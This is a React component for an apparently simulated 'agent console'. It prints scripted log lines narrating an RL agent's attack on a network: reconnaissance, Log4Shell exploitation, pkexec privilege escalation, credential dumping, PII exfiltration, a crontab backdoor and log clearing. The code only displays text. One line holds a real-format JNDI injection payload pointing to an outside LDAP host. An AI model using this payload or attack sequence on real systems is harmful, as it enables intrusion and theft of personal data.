"use client";

import { useEffect, useRef, useState } from "react";
import { Terminal } from "lucide-react";

interface LogEntry {
  id: number;
  timestamp: string;
  level: "INFO" | "WARN" | "ATTACK" | "SUCCESS" | "ERROR";
  message: string;
}

const agentActions = [
  { level: "INFO" as const, message: "Initializing RL agent v3.2.1 — target: 10.0.2.5 (DB-CROWN)" },
  { level: "INFO" as const, message: "Loading exploit modules: CVE-2023-44487, CVE-2021-44228, MS17-010" },
  { level: "ATTACK" as const, message: "RECON — Port scan initiated on 10.0.1.10 (WEB-01)" },
  { level: "INFO" as const, message: "Discovered open ports: 22, 80, 443, 8080 on 10.0.1.10" },
  { level: "ATTACK" as const, message: "INITIAL ACCESS — Attempting HTTP exploit on port 8080" },
  { level: "WARN" as const, message: "WAF detected — switching to evasion technique delta-7" },
  { level: "ATTACK" as const, message: "Injecting log4shell payload: ${jndi:ldap://185.220.101.x/ex}" },
  { level: "SUCCESS" as const, message: "SHELL OBTAINED — RCE on 10.0.1.10 via CVE-2021-44228" },
  { level: "ATTACK" as const, message: "PRIVILEGE ESCALATION — Running LinPEAS enumeration script" },
  { level: "INFO" as const, message: "Found SUID binary: /usr/bin/pkexec — CVE-2021-4034 candidate" },
  { level: "SUCCESS" as const, message: "ROOT OBTAINED — /usr/bin/pkexec privilege escalation success" },
  { level: "ATTACK" as const, message: "LATERAL MOVEMENT — Pivoting to internal subnet 10.0.2.0/24" },
  { level: "INFO" as const, message: "ARP scan: discovered 10.0.2.5 (PostgreSQL 14.2)" },
  { level: "ATTACK" as const, message: "Attempting credential dump from /etc/shadow" },
  { level: "SUCCESS" as const, message: "Credentials harvested: postgres:$6$rounds=656000$..." },
  { level: "ATTACK" as const, message: "EXFILTRATION — Connecting to DB-CROWN on 10.0.2.5:5432" },
  { level: "SUCCESS" as const, message: "Database access granted — enumerating tables" },
  { level: "ATTACK" as const, message: "SELECT * FROM customers LIMIT 10000 — exfiltrating PII" },
  { level: "INFO" as const, message: "Agent reward: +47.3 — episode checkpoint saved" },
  { level: "WARN" as const, message: "IDS alert triggered — adapting attack vector" },
  { level: "ATTACK" as const, message: "Deploying persistence: crontab backdoor injected" },
  { level: "INFO" as const, message: "Reward total: 892.4 — convergence at 94.2%" },
  { level: "ATTACK" as const, message: "COVERING TRACKS — Clearing /var/log/auth.log, bash_history" },
  { level: "SUCCESS" as const, message: "Mission objective COMPLETE — 47,832 records exfiltrated" },
  { level: "INFO" as const, message: "Episode 156 complete — resetting environment for next run" },
];

function getTimestamp(): string {
  const now = new Date();
  return `${String(now.getHours()).padStart(2, "0")}:${String(now.getMinutes()).padStart(2, "0")}:${String(now.getSeconds()).padStart(2, "0")}.${String(now.getMilliseconds()).padStart(3, "0")}`;
}

const levelColors: Record<string, string> = {
  INFO: "#00E5FF",
  WARN: "#FFAB00",
  ATTACK: "#FF3366",
  SUCCESS: "#00BFA5",
  ERROR: "#FF6B6B",
};

const levelBg: Record<string, string> = {
  INFO: "rgba(0,229,255,0.08)",
  WARN: "rgba(255,171,0,0.08)",
  ATTACK: "rgba(255,51,102,0.1)",
  SUCCESS: "rgba(0,191,165,0.08)",
  ERROR: "rgba(255,107,107,0.08)",
};

export default function HackerTerminal({ isRunning }: { isRunning: boolean }) {
  const [logs, setLogs] = useState<LogEntry[]>([]);
  const [actionIndex, setActionIndex] = useState(0);
  const bottomRef = useRef<HTMLDivElement>(null);
  const idRef = useRef(0);

  useEffect(() => {
    if (!isRunning) return;

    const interval = setInterval(() => {
      const action = agentActions[actionIndex % agentActions.length];
      const entry: LogEntry = {
        id: idRef.current++,
        timestamp: getTimestamp(),
        level: action.level,
        message: action.message,
      };
      setLogs(prev => [...prev.slice(-80), entry]);
      setActionIndex(i => i + 1);
    }, 800 + Math.random() * 700);

    return () => clearInterval(interval);
  }, [isRunning, actionIndex]);

  useEffect(() => {
    bottomRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [logs]);

  return (
    <div className="flex flex-col h-full">
      {/* Header */}
      <div className="flex items-center gap-2 px-4 py-2.5 border-b border-[rgba(0,229,255,0.1)]"
        style={{ background: "rgba(0,229,255,0.04)" }}
      >
        <Terminal className="w-4 h-4 text-[#00E5FF]" />
        <span className="text-[#00E5FF] text-xs font-mono font-bold tracking-wider">AGENT CONSOLE</span>
        <div className="ml-auto flex items-center gap-2">
          {isRunning && (
            <div className="flex items-center gap-1.5">
              <div className="w-1.5 h-1.5 rounded-full bg-[#FF3366] animate-pulse" style={{ boxShadow: "0 0 6px #FF3366" }} />
              <span className="text-[#FF3366] text-[10px] font-mono">LIVE</span>
            </div>
          )}
          <span className="text-gray-600 text-[10px] font-mono">{logs.length} events</span>
        </div>
      </div>

      {/* Terminal body */}
      <div className="flex-1 overflow-y-auto p-3 font-mono text-[11px] space-y-0.5"
        style={{ background: "rgba(0,0,0,0.3)" }}
      >
        {/* Boot sequence if empty */}
        {logs.length === 0 && (
          <div className="text-gray-600 space-y-1">
            <p className="text-[#00E5FF] opacity-40">╔══════════════════════════════════════════╗</p>
            <p className="text-[#00E5FF] opacity-40">║    VANGUARD AI AGENT TERMINAL v3.2.1    ║</p>
            <p className="text-[#00E5FF] opacity-40">╚══════════════════════════════════════════╝</p>
            <p className="mt-2 text-gray-700">Awaiting simulation start...</p>
            <p className="text-gray-700">Press START to initialize agent.</p>
          </div>
        )}

        {logs.map((log) => (
          <div key={log.id} className="flex gap-2 items-start py-0.5 px-2 rounded"
            style={{ background: levelBg[log.level] }}
          >
            <span className="text-gray-600 text-[10px] shrink-0 mt-0.5">{log.timestamp}</span>
            <span className="text-[10px] font-bold px-1.5 py-px rounded shrink-0"
              style={{
                color: levelColors[log.level],
                background: `${levelColors[log.level]}15`,
                border: `1px solid ${levelColors[log.level]}30`,
              }}
            >{log.level}</span>
            <span className="text-gray-300 leading-relaxed break-all">{log.message}</span>
          </div>
        ))}

        {isRunning && (
          <div className="flex gap-1 items-center mt-1 text-[#00E5FF]">
            <span className="opacity-70">›</span>
            <span className="animate-pulse">_</span>
          </div>
        )}

        <div ref={bottomRef} />
      </div>
    </div>
  );
}
